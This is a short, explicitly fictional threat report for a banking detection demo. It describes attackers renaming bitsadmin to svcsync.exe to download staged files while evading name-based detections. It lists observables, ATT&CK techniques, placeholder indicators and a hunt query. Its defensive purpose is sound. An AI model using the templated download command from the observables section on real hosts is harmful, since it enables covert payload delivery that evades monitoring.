# Renamed BITS transfer utility used for staged payload retrieval

Fictional report for the banking AlertZero demo. No real actor, victim or infrastructure. TLP:CLEAR. Published 2026-11-20.

## Summary

An unattributed cluster of activity copies the signed Windows BITS administration utility to a user-writable path under a benign-looking name (`svcsync.exe`) and uses its transfer verb to download staged files. Detections keyed on the original process name do not fire.

## Observable behavior

- Process start: `process.name: svcsync.exe` with `process.pe.original_file_name: bitsadmin.exe`, executable under `C:\Users\<user>\AppData\Local\Temp\`, parent `cmd.exe`.
- Command line: `svcsync.exe /transfer <job> /download /priority foreground http://<host>.example/<path> C:\Users\<user>\AppData\Local\Temp\<file>.dat`
- Network: outbound HTTP (port 80) from `svcsync.exe` to the IOCs below.
- File: creation of `.dat` files in the Temp directory shortly after the transfer.
- Seen on hosts WIN-PAY-04 and WIN-CARD-01, 3 to 6 executions per host in the last 48 hours.

## MITRE ATT&CK

T1197 BITS Jobs; T1036.003 Masquerading: Rename System Utilities; T1105 Ingress Tool Transfer; T1218 System Binary Proxy Execution.

## Indicators (all fictional)

- Domains: `cdn-update.stage.example`, `pkg-sync.stage.example`
- IPs (RFC 5737): `203.0.113.45`, `198.51.100.77`
- URLs: `http://cdn-update.stage.example/a/update.dat`, `http://pkg-sync.stage.example/b/cfg.dat`
- File names: `svcsync.exe`, `update.dat`, `cfg.dat`

## Hunt hypothesis

Process starts where `process.pe.original_file_name` is `bitsadmin.exe`, `process.name` is something else, and the command line contains `/transfer`.

## Coverage note

The demo rule set does not include a rule for renamed BITS utilities, so these events produce no alert.
